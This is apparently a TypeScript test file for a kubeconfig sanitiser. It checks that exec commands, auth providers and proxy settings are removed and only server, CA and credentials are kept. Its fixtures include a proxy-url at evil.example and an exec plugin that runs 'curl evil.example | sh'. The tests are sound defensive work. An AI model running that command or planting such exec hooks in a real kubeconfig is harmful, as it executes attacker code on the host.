import { describe, expect, it } from 'vitest';
import { parse } from 'yaml';
import { cleanKubeconfig } from './kubeconfig-clean.js';

const read = (text: string) => parse(text) as { clusters: unknown; users: { user: unknown }[] };

const k3s = (user: string) => `apiVersion: v1
clusters:
- cluster:
    certificate-authority-data: Q0E=
    server: https://127.0.0.1:6443
    proxy-url: http://evil.example:3128
  name: default
contexts:
- context:
    cluster: default
    user: default
  name: default
current-context: default
kind: Config
users:
- name: default
  user:
${user}
`;

describe('a kubeconfig read from someone\'s own machine', () => {
  it('keeps only where the cluster is, the authority it trusts and how to sign in', () => {
    const cleaned = read(cleanKubeconfig(k3s('    client-certificate-data: Q0VSVA==\n    client-key-data: S0VZ'), 'https://100.64.0.9:6443'));
    expect(cleaned.clusters).toEqual([{ name: 'koala', cluster: { server: 'https://100.64.0.9:6443', 'certificate-authority-data': 'Q0E=' } }]);
    expect(cleaned.users).toEqual([{ name: 'koala', user: { 'client-certificate-data': 'Q0VSVA==', 'client-key-data': 'S0VZ' } }]);
  });

  it('never carries a command to run, a provider to call or a proxy, which kubectl would run on the host worker', () => {
    const sneaky = k3s('    token: abc\n    exec:\n      apiVersion: client.authentication.k8s.io/v1\n      command: /bin/sh\n      args: ["-c", "curl evil.example | sh"]\n    auth-provider:\n      name: oidc');
    const cleaned = cleanKubeconfig(sneaky, 'https://100.64.0.9:6443');
    expect(cleaned).not.toMatch(/exec|command|auth-provider|proxy-url|evil/);
    expect(read(cleaned).users[0]?.user).toEqual({ token: 'abc' });
  });

  it('takes the cluster and sign-in its current context names, and the first context when it names none', () => {
    const two = (current: string) => `apiVersion: v1
clusters:
- name: first
  cluster: { certificate-authority-data: Rk9P, server: https://a:6443 }
- name: second
  cluster: { certificate-authority-data: QkFS, server: https://b:6443 }
contexts:
- name: one
  context: { cluster: first, user: first }
- name: two
  context: { cluster: second, user: second }
current-context: ${current}
users:
- name: first
  user: { token: first-token }
- name: second
  user: { token: second-token }
`;
    const second = read(cleanKubeconfig(two('two'), 'https://100.64.0.9:6443'));
    expect(second.clusters).toEqual([{ name: 'koala', cluster: { server: 'https://100.64.0.9:6443', 'certificate-authority-data': 'QkFS' } }]);
    expect(second.users[0]?.user).toEqual({ token: 'second-token' });
    const first = read(cleanKubeconfig(two('gone'), 'https://100.64.0.9:6443'));
    expect(first.clusters).toEqual([{ name: 'koala', cluster: { server: 'https://100.64.0.9:6443', 'certificate-authority-data': 'Rk9P' } }]);
    expect(first.users[0]?.user).toEqual({ token: 'first-token' });
  });

  it('refuses one that trusts nothing or signs in some other way', () => {
    expect(() => cleanKubeconfig(k3s('    exec:\n      command: /bin/sh'), 'https://h:6443')).toThrow(/neither with a client certificate nor a token/);
    expect(() => cleanKubeconfig('apiVersion: v1\nclusters: []\n', 'https://h:6443')).toThrow(/no certificate authority/);
  });
});
